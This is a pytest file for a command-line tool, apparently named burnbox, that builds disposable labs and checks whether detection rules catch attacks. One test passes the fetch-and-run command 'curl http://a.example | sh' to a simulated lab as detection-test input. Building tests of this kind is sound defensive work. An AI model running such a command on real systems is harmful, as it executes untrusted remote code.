from __future__ import annotations

import json
import sys

import pytest
import yaml
from conftest import REPO
from typer.testing import CliRunner

from burnbox.cli import app
from burnbox.config import load_config
from burnbox.envfile import ENV_EXAMPLE, parse_env
from burnbox.errors import ConfigError

SUITE = str(REPO / "examples" / "suites" / "linux_curl_pipe_sh.burnbox.yaml")
FAILING = """
name: failing
rule_inline:
  title: Never
  detection: {sel: {Image: /nothing}, condition: sel}
true_positives: [{name: a, command: id}]
"""


@pytest.fixture(autouse=True)
def workspace(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)


def invoke(*arguments: str, stdin: str | None = None, code: int = 0):
    result = CliRunner().invoke(app, list(arguments), input=stdin)
    assert result.exit_code == code, result.output
    return result


def test_init_with_flags_writes_a_config_that_loads(tmp_path):
    result = invoke(
        *("init", "--os", "windows", "--driver", "hyperv", "--sensor", "crowdstrike-falcon"),
        *("--telemetry", "logscale", "--profile-name", "work", "--output", "conf/burnbox.yaml"),
    )
    assert "Sensor downloads" in result.output
    loaded = load_config(tmp_path / "conf" / "burnbox.yaml")
    profile = loaded.profile()
    assert (profile.name, profile.driver.value, profile.sensor.kind.value) == ("work", "hyperv", "crowdstrike-falcon")
    assert profile.sensor.grouping_tag == "burnbox-ephemeral"
    assert (tmp_path / "conf" / ".env.example").read_text() == ENV_EXAMPLE


def test_init_asks_for_missing_answers(tmp_path):
    result = invoke("init", "--driver", "docker", stdin="beos\nlinux\nlocal-telemetry\nlocal-sigma\nmine\n")
    assert "Pick one of: linux, windows" in result.output
    data = yaml.safe_load((tmp_path / "burnbox.yaml").read_text())
    assert data["default_profile"] == "mine"
    assert data["profiles"]["mine"]["driver"] == "docker"


def test_init_adds_profiles_and_protects_existing_ones(tmp_path):
    invoke("init", "--defaults", "--profile-name", "one")
    invoke("init", "--defaults", "--profile-name", "two", "--driver", "qemu")
    assert set(yaml.safe_load((tmp_path / "burnbox.yaml").read_text())["profiles"]) == {"one", "two"}
    assert "already has a profile" in invoke("init", "--defaults", "--profile-name", "one", code=2).output
    invoke("init", "--defaults", "--profile-name", "one", "--force")


def test_init_keeps_an_existing_env_example(tmp_path):
    (tmp_path / ".env.example").write_text("MINE=\n")
    invoke("init", "--defaults")
    assert (tmp_path / ".env.example").read_text() == "MINE=\n"


def test_init_refuses_impossible_combinations():
    result = invoke("init", "--defaults", "--os", "linux", "--driver", "hyperv", code=2)
    assert "PowerShell Direct" in result.output


@pytest.mark.parametrize("sensor", ["local-telemetry", "sysmon", "crowdstrike-falcon", "custom"])
@pytest.mark.parametrize("driver", ["docker", "qemu", "lima", "local-mock"])
def test_init_output_always_loads(sensor, driver):
    invoke("init", "--defaults", "--driver", driver, "--sensor", sensor)
    assert load_config().profile().driver.value == driver


def test_lab_lifecycle():
    lab_id = json.loads(invoke("up", "--json").output)["lab_id"]
    assert lab_id in invoke("status").output
    assert "simulated, not run" in invoke("exec", lab_id, "curl http://a.example | sh").output
    assert "/usr/bin/curl" in invoke("telemetry", lab_id).output
    invoke("snapshot", lab_id, "clean")
    invoke("revert", lab_id, "clean")
    assert f"Destroyed {lab_id}" in invoke("nuke", lab_id).output
    assert json.loads(invoke("status", "--json").output) == []


def test_nuke_all():
    invoke("up")
    invoke("up", "local-mock-windows")
    assert invoke("nuke", "--all").output.count("Destroyed") == 2
    assert "No labs" in invoke("nuke", "--all").output
    invoke("nuke", code=2)
    assert "no active lab" in invoke("nuke", "lab-0123456789", code=2).output


@pytest.mark.skipif(sys.platform == "win32", reason="runs a POSIX shell")
def test_exec_returns_the_exit_code(tmp_path):
    profiles = {"real": {"driver_options": {"mode": "execute"}}}
    (tmp_path / "burnbox.yaml").write_text(yaml.safe_dump({"default_profile": "real", "profiles": profiles}))
    lab_id = json.loads(invoke("up", "--json").output)["lab_id"]
    result = invoke("exec", lab_id, "echo visible; exit 7", code=7)
    assert "visible" in result.output
    assert json.loads(invoke("exec", lab_id, "echo x", "--json").stdout)["stdout"] == "x\n"


def test_verify_example():
    output = invoke("verify", SUITE).output
    assert "Attacks caught:    2/2" in output
    assert "pass-with-evasion-gaps" in output
    assert "commands were parsed into events, not run" in output


def test_verify_json():
    report = json.loads(invoke("verify", SUITE, "--json").stdout)
    assert (report["recall"], report["fp_rate"]) == (1.0, 0.0)


def test_verify_exit_codes(tmp_path):
    (tmp_path / "failing.yaml").write_text(FAILING)
    assert "Verdict: fail" in invoke("verify", "failing.yaml", code=1).output
    assert "cannot read" in invoke("verify", "none.yaml", code=2).output


def test_verify_in_a_running_lab():
    lab_id = json.loads(invoke("up", "--json").output)["lab_id"]
    assert f"Lab kept: {lab_id}" in invoke("verify", SUITE, "--lab", lab_id).output
    assert lab_id in invoke("status").output


def test_doctor():
    checks = {check["name"]: check for check in json.loads(invoke("doctor", "--json").stdout)}
    assert {"python", "docker", "hyperv", "qemu", "lima", "local-mock"} <= set(checks)
    assert checks["local-mock"]["ok"]
    assert "local-mock" in invoke("doctor").output


def test_unknown_profile_lists_the_choices():
    assert "docker-linux, identity-local, local-mock, local-mock-windows" in invoke("up", "nope", code=2).output


def test_config_errors_name_the_field(tmp_path):
    (tmp_path / "burnbox.yaml").write_text("profiles: {a: {os: beos}}\n")
    assert "profiles.a.os" in invoke("status", code=2).output
    assert "cannot read" in invoke("--config", "none.yaml", "status", code=2).output


def test_example_config_is_valid():
    loaded = load_config(REPO / "examples" / "burnbox.example.yaml")
    assert {"linux-docker", "windows-hyperv-falcon", "local-mock"} <= set(loaded.config.profiles)


def test_env_example_holds_no_values():
    assert (REPO / ".env.example").read_text() == ENV_EXAMPLE
    values = {name: value for name, value in parse_env(ENV_EXAMPLE, "x").items() if value}
    assert values == {"FALCON_BASE_URL": "https://api.crowdstrike.com"}


def test_env_file_format():
    assert parse_env("# note\nexport A='x y'\nB=\"1\"\n\nC=a=b\n", "x") == {"A": "x y", "B": "1", "C": "a=b"}
    with pytest.raises(ConfigError, match="line 1"):
        parse_env("oops", ".env")
